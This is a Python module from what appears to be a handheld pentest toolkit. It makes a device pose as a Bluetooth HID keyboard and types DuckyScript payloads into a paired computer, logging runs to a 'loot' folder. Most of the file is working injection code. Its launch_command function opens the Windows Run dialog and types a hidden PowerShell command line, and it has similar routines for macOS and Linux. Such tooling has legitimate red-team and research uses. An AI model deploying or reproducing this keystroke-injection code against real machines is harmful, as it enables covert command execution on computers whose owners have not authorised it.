"""Cinder BlueKey: Bluetooth HID keyboard injection.

The CardputerZero stops ``bluetoothd``, takes the HCI adapter through Bumble,
and advertises a Bluetooth Classic HID keyboard.  A paired host sees an
ordinary keyboard; DuckyScript text is converted to boot-keyboard reports and
sent over the HID interrupt channel.

This is the wireless counterpart to BadUSB.  It requires root, a working
Bluetooth adapter, and an explicit confirm click in the screen.  The
Bluetooth service is restored when the session stops or Cinder exits.
"""

from __future__ import annotations

import asyncio
import datetime as dt
import os
import subprocess
import sys
import threading
import time
from pathlib import Path
from types import SimpleNamespace

from ..config import Paths
from . import badusb
from .capability import tool

VENDOR_WHEEL = "bumble-*.whl"
SDP_HANDLE = 0x00010001
LOG_DIR = "bluekey"


class BlueKeyError(RuntimeError):
    pass


_BUMBLE: SimpleNamespace | None = None
_IMPORT_ERROR = ""


def _load_bumble() -> SimpleNamespace:
    """Import Bumble, falling back to the wheel shipped with Cinder."""
    global _BUMBLE, _IMPORT_ERROR
    if _BUMBLE is not None:
        return _BUMBLE
    if _IMPORT_ERROR:
        raise BlueKeyError(_IMPORT_ERROR)
    try:
        try:
            import bumble  # noqa: F401
        except ImportError:
            root = Path(__file__).resolve().parents[2]
            wheel = next((root / "assets" / "vendor").glob(VENDOR_WHEEL), None)
            if wheel is None:
                raise
            sys.path.insert(0, str(wheel))
            import bumble  # noqa: F401
        from bumble.core import UUID
        from bumble.device import Device, DeviceConfiguration
        from bumble.hid import Device as HidDevice
        from bumble.pairing import PairingConfig
        from bumble.sdp import DataElement, ServiceAttribute
        from bumble.transport import open_transport
    except Exception as exc:  # missing wheel, dependency or unsupported Python
        _IMPORT_ERROR = f"Bluetooth HID stack unavailable: {exc}"
        raise BlueKeyError(_IMPORT_ERROR) from exc
    _BUMBLE = SimpleNamespace(
        UUID=UUID, Device=Device, DeviceConfiguration=DeviceConfiguration,
        HidDevice=HidDevice, PairingConfig=PairingConfig,
        DataElement=DataElement, ServiceAttribute=ServiceAttribute,
        open_transport=open_transport,
    )
    return _BUMBLE


def _run(argv: list[str], timeout: float = 12) -> tuple[int, str]:
    try:
        proc = subprocess.run(argv, capture_output=True, text=True,
                              timeout=timeout, errors="replace", check=False)
        return proc.returncode, (proc.stdout + proc.stderr).strip()
    except (OSError, subprocess.TimeoutExpired) as exc:
        return 126, str(exc)


def capability() -> tuple[str, str]:
    if os.geteuid() != 0:
        return "unavailable", "BlueKey needs root (run CINDER as the service)"
    if not Path("/sys/class/bluetooth").is_dir():
        return "unavailable", "no Bluetooth adapter"
    if not any(Path("/sys/class/bluetooth").iterdir()):
        return "unavailable", "no Bluetooth controller"
    if tool("systemctl") is None:
        return "unavailable", "systemctl is missing"
    try:
        _load_bumble()
    except BlueKeyError as exc:
        return "unavailable", str(exc)
    return "ready", "Classic HID keyboard; bluetoothd is paused while active"


def short_status() -> str:
    if _SESSION.running:
        return _SESSION.state
    status, _detail = capability()
    return "ready" if status == "ready" else "unavailable"


def report_for(mod: int, key: int) -> bytes:
    """Boot-keyboard input report (modifier, reserved, six keycodes)."""
    return bytes((mod & 0xFF, 0, key & 0xFF, 0, 0, 0, 0, 0))


def report_for_text(ch: str) -> bytes | None:
    pair = badusb.ASCII_MAP.get(ch)
    return report_for(*pair) if pair else None


def report_for_combo(tokens: list[str]) -> bytes | None:
    combo = badusb.parse_combo(tokens)
    return report_for(*combo) if combo else None


def _u8(data, value: int):
    return data.unsigned_integer_8(value)


def _u16(data, value: int):
    return data.unsigned_integer_16(value)


def _u32(data, value: int):
    return data.unsigned_integer_32(value)


def _uuid(data, core_uuid, value: int):
    return data.uuid(core_uuid.from_16_bits(value))


def _seq(data, *values):
    return data.sequence(values)


def _text(data, value):
    if isinstance(value, str):
        value = value.encode("utf-8")
    return data.text_string(value)


def sdp_record(bumble: SimpleNamespace | None = None) -> list:
    """Build the Bluetooth HID service record advertised over SDP."""
    api = bumble or _load_bumble()
    D = api.DataElement
    S = api.ServiceAttribute
    U = api.UUID
    descriptor = badusb.REPORT_DESC
    return [
        S(0x0000, _u32(D, SDP_HANDLE)),
        S(0x0001, _seq(D, _uuid(D, U, 0x1124))),
        S(0x0004, _seq(D, _seq(D, _uuid(D, U, 0x0100), _u16(D, 0x0011)),
                      _seq(D, _uuid(D, U, 0x1124)))),
        S(0x0006, _seq(D, _u16(D, 0x0409), _u16(D, 0x0100), _u16(D, 0x0101))),
        S(0x0009, _seq(D, _seq(D, _uuid(D, U, 0x1124), _u16(D, 0x0101)))),
        S(0x000D, _seq(D, _seq(D, _seq(D, _uuid(D, U, 0x0100), _u16(D, 0x0013)),
                             _seq(D, _uuid(D, U, 0x1124))))),
        S(0x0100, _text(D, "CINDER BlueKey")),
        S(0x0200, _u16(D, 0x0100)),
        S(0x0201, _u16(D, 0x0111)),
        S(0x0202, _u8(D, 0x40)),
        S(0x0203, _u8(D, 0x00)),
        S(0x0204, D.boolean(True)),
        S(0x0205, D.boolean(True)),
        S(0x0206, _seq(D, _seq(D, _u8(D, 0x22), _text(D, descriptor)))),
        S(0x0207, _seq(D, _seq(D, _u16(D, 0x0409), _u16(D, 0x0100),
                              _u16(D, 0x0101)))),
        S(0x0209, D.boolean(False)),
        S(0x020A, D.boolean(True)),
        S(0x020B, _u16(D, 0x0101)),
        S(0x020C, _u16(D, 0x0C80)),
        S(0x020D, D.boolean(True)),
        S(0x020E, D.boolean(True)),
    ]


class Session:
    """One Bluetooth HID keyboard.  Start/stop is exclusive with bluetoothd."""

    def __init__(self) -> None:
        self.state = "idle"
        self.error = ""
        self.host = ""
        self._thread: threading.Thread | None = None
        self._loop: asyncio.AbstractEventLoop | None = None
        self._ready = threading.Event()
        self._stop_requested = False
        self._connected: asyncio.Event | None = None
        self._hid = None
        self._device = None
        self._bt_stopped = False

    @property
    def running(self) -> bool:
        return bool(self._thread and self._thread.is_alive())

    def start(self, job=None) -> None:
        if self.running:
            return
        self.state = "starting"
        self.error = ""
        self.host = ""
        self._ready.clear()
        self._stop_requested = False
        self._thread = threading.Thread(target=self._thread_main,
                                        name="cinder-bluekey", daemon=True)
        self._thread.start()
        if job:
            job.log("# starting Bluetooth HID keyboard")
        if not self._ready.wait(18):
            self.stop()
            raise BlueKeyError(self.error or "BlueKey did not start in time")
        if self.state == "error":
            raise BlueKeyError(self.error or "BlueKey failed to start")
        if job:
            job.log("+ Bluetooth HID advertising")

    def _thread_main(self) -> None:
        try:
            asyncio.run(self._run())
        except Exception as exc:
            self.state = "error"
            self.error = str(exc)
        finally:
            if self._bt_stopped:
                _run(["systemctl", "start", "bluetooth"], timeout=20)
                self._bt_stopped = False
            if self.state != "error":
                self.state = "idle"
            self._ready.set()

    async def _run(self) -> None:
        api = _load_bumble()
        self._loop = asyncio.get_running_loop()
        self._connected = asyncio.Event()
        _run(["systemctl", "stop", "bluetooth"], timeout=20)
        self._bt_stopped = True
        transport = await api.open_transport("hci-socket:0")
        async with transport as (source, sink):
            config = api.DeviceConfiguration()
            config.name = "CINDER BlueKey"
            config.classic_enabled = True
            config.le_enabled = False
            config.class_of_device = 0x000540
            device = api.Device.from_config_with_hci(config, source, sink)
            device.sdp_service_records = {SDP_HANDLE: sdp_record(api)}
            device.pairing_config_factory = lambda connection: api.PairingConfig(
                mitm=False, bonding=True)
            await device.power_on()
            hid = api.HidDevice(device)
            hid.register_get_report_cb(self._get_report)
            hid.register_get_protocol_cb(self._get_protocol)
            hid.register_set_protocol_cb(self._set_protocol)
            self._device = device
            self._hid = hid

            def connected(connection) -> None:
                self.host = str(connection.peer_address)
                self.state = "connected"
                if self._connected is not None:
                    self._connected.set()
                connection.on(connection.EVENT_DISCONNECTION, disconnected)

            def disconnected(_reason: int) -> None:
                self.host = ""
                self.state = "advertising"
                if self._connected is not None:
                    self._connected.clear()

            device.on(device.EVENT_CONNECTION, connected)
            await device.set_discoverable(True)
            await device.set_connectable(True)
            self.state = "advertising"
            self._ready.set()
            while not self._stop_requested:
                await asyncio.sleep(0.2)
            try:
                await device.set_discoverable(False)
                await device.set_connectable(False)
            except Exception:
                pass

    def _get_report(self, report_id: int, report_type: int, buffer_size: int):
        api = _load_bumble()
        payload = report_for(0, 0)
        return api.HidDevice.GetSetStatus(
            data=payload, status=api.HidDevice.GetSetReturn.SUCCESS)

    def _get_protocol(self):
        api = _load_bumble()
        return api.HidDevice.GetSetStatus(
            data=b"\x01", status=api.HidDevice.GetSetReturn.SUCCESS)

    def _set_protocol(self, mode: int):
        api = _load_bumble()
        return api.HidDevice.GetSetStatus(
            data=b"", status=api.HidDevice.GetSetReturn.SUCCESS)

    def _send(self, report: bytes) -> None:
        if self._connected is None or self._hid is None:
            raise BlueKeyError("Bluetooth HID is not ready")

        async def send():
            await self._connected.wait()
            for _ in range(100):
                if getattr(self._hid, "l2cap_intr_channel", None) is not None:
                    self._hid.send_data(report)
                    return
                await asyncio.sleep(0.05)
            raise BlueKeyError("host connected but the HID interrupt channel is closed")

        future = asyncio.run_coroutine_threadsafe(send(), self._loop)
        future.result(timeout=8)

    def tap(self, mod: int, key: int, hold_s: float = 0.006) -> None:
        try:
            self._send(report_for(mod, key))
            time.sleep(hold_s)
        finally:
            self._send(report_for(0, 0))
            time.sleep(0.004)

    def type_string(self, text: str, char_delay_ms: int = 0) -> None:
        for ch in text:
            report = report_for_text(ch)
            if report is None:
                continue
            try:
                self._send(report)
                time.sleep(0.005)
            finally:
                self._send(report_for(0, 0))
            if char_delay_ms:
                time.sleep(char_delay_ms / 1000.0)

    def stop(self) -> None:
        self._stop_requested = True
        thread = self._thread
        if thread is not None:
            thread.join(timeout=10)
        if thread is not None and thread.is_alive():
            # Keep ownership state until the worker actually exits; its
            # finally block restarts bluetoothd and start() stays blocked.
            self.state = "error"
            self.error = "BlueKey worker is still stopping"
            return
        if self._bt_stopped:
            _run(["systemctl", "start", "bluetooth"], timeout=20)
            self._bt_stopped = False
        self._thread = None
        self._loop = None
        self._hid = None
        self._device = None
        self.host = ""
        if self.state != "error":
            self.state = "idle"


_SESSION = Session()


def start(job=None) -> Session:
    _SESSION.start(job)
    return _SESSION


def stop() -> None:
    _SESSION.stop()


def session() -> Session:
    return _SESSION


def test_typing(text: str, job=None) -> None:
    if not _SESSION.running or not _SESSION.host:
        raise BlueKeyError("start BlueKey and pair a host first")
    if job:
        job.log(f"# typing {len(text)} characters")
    _SESSION.type_string(text)
    if job:
        job.log("+ test string sent")


def _sleep(job, seconds: float) -> None:
    end = time.monotonic() + max(0.0, seconds)
    while time.monotonic() < end:
        if job is not None and job.cancel_event.is_set():
            return
        time.sleep(min(0.05, end - time.monotonic()))


def run_script(path: Path, paths: Paths, job) -> int:
    """Type a DuckyScript file over the active Bluetooth HID session."""
    if not _SESSION.running or not _SESSION.host:
        raise BlueKeyError("start BlueKey and pair a host first")
    loot = paths.data / "loot" / LOG_DIR
    loot.mkdir(parents=True, exist_ok=True, mode=0o700)
    stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
    transcript = loot / f"{stamp}-{path.stem}.log"
    suffix = 1
    while transcript.exists():
        suffix += 1
        transcript = loot / f"{stamp}-{path.stem}-{suffix}.log"
    handle = open(transcript, "w", encoding="utf-8")  # noqa: SIM115
    try:
        os.chmod(transcript, 0o600)
    except OSError:
        pass
    result = 2
    default_delay_ms = 0
    previous: str | None = None
    try:
        lines = path.read_text(encoding="utf-8", errors="replace").splitlines()
        job.log(f"# BlueKey {path.name}")
        job.log(f"# transcript {transcript}")

        def execute(raw: str, lineno: int) -> None:
            nonlocal default_delay_ms
            stripped = raw.strip()
            if not stripped or stripped.upper() == "REM" or \
                    stripped.upper().startswith(("REM ", "REM\t")):
                return
            if stripped.startswith("#"):
                return
            parts = stripped.split(" ", 1)
            command = parts[0].upper()
            rest = parts[1] if len(parts) > 1 else ""
            if command in ("DEFAULT_DELAY", "DEFAULTDELAY"):
                default_delay_ms = max(0, int(rest.strip() or "0"))
                job.log(f"  L{lineno:02d}: DEFAULT_DELAY {default_delay_ms}ms")
            elif command == "DELAY":
                delay = max(0, int(rest.strip() or "0"))
                job.log(f"  L{lineno:02d}: DELAY {delay}ms")
                _sleep(job, delay / 1000.0)
            elif command in ("STRING", "STRINGLN"):
                preview = rest if len(rest) <= 36 else rest[:33] + "..."
                job.log(f"  L{lineno:02d}: {command} {preview!r}")
                _SESSION.type_string(rest)
                if command == "STRINGLN":
                    _SESSION.tap(0, badusb.SPECIAL_KEYS["ENTER"])
            else:
                tokens = stripped.split()
                report = report_for_combo(tokens)
                if report is None:
                    job.log(f"!L{lineno:02d}: unknown command {stripped!r}")
                else:
                    job.log(f"  L{lineno:02d}: KEY {'+'.join(tokens)}")
                    try:
                        _SESSION._send(report)
                        time.sleep(0.006)
                    finally:
                        _SESSION._send(report_for(0, 0))
            if default_delay_ms:
                _sleep(job, default_delay_ms / 1000.0)

        for index, line in enumerate(lines, start=1):
            if job.cancel_event.is_set():
                job.log("!cancelled")
                result = 130
                return result
            stripped = line.strip()
            if stripped.upper().startswith("REPEAT ") and previous is not None:
                try:
                    count = max(1, min(10000, int(stripped.split()[1])))
                except (IndexError, ValueError):
                    count = 1
                for _ in range(count):
                    if job.cancel_event.is_set():
                        job.log("!cancelled")
                        result = 130
                        return result
                    execute(previous, index)
            else:
                execute(line, index)
                if stripped and not stripped.upper().startswith(
                        ("REM", "DELAY", "DEFAULT", "#", "REPEAT")):
                    previous = line
        job.progress(1.0, "payload finished")
        job.log("+ DuckyScript finished over Bluetooth")
        result = 0
        return result
    except Exception as exc:
        job.log(f"!BlueKey: {exc}")
        return result
    finally:
        job.log(f"# result {result}")
        handle.close()




COMMAND_TARGETS = {
    "windows": "Windows (Run dialog)",
    "macos": "macOS (Spotlight + Terminal)",
    "linux": "Linux (terminal shortcut)",
    "generic": "Generic (type command)",
}


def launch_command(command: str, target: str = "linux", job=None) -> None:
    """Open a command surface on the paired host and type a command.

    This is a convenience wrapper around HID typing, not a remote shell.  The
    host must be unlocked and must have already trusted the keyboard.
    """
    text = str(command or "").strip()
    if not text:
        raise BlueKeyError("command is empty")
    if not _SESSION.running or not _SESSION.host:
        raise BlueKeyError("start BlueKey and pair a host first")
    target = target if target in COMMAND_TARGETS else "generic"
    if job:
        job.log(f"# {COMMAND_TARGETS[target]}")
        job.log(f"# command {text[:80]}")
    if target == "windows":
        _SESSION.tap(0x08, badusb.ASCII_MAP["r"][1])
        _sleep(job, 0.8)
        _SESSION.type_string(f'powershell -NoP -NonI -W Hidden -Command "{text}"')
        _SESSION.tap(0, badusb.SPECIAL_KEYS["ENTER"])
    elif target == "macos":
        _SESSION.tap(0x08, badusb.SPECIAL_KEYS["SPACE"])
        _sleep(job, 0.6)
        _SESSION.type_string("Terminal")
        _SESSION.tap(0, badusb.SPECIAL_KEYS["ENTER"])
        _sleep(job, 1.2)
        _SESSION.type_string(text)
        _SESSION.tap(0, badusb.SPECIAL_KEYS["ENTER"])
    elif target == "linux":
        _SESSION.tap(0x05, badusb.ASCII_MAP["t"][1])
        _sleep(job, 1.0)
        _SESSION.type_string(text)
        _SESSION.tap(0, badusb.SPECIAL_KEYS["ENTER"])
    else:
        _SESSION.type_string(text)
        _SESSION.tap(0, badusb.SPECIAL_KEYS["ENTER"])
    if job:
        job.log("+ command typed")


def stop_from_panic() -> None:
    try:
        if _SESSION.running:
            _SESSION.stop()
    except Exception:
        pass
    try:
        _run(["systemctl", "start", "bluetooth"], timeout=20)
    except Exception:
        pass
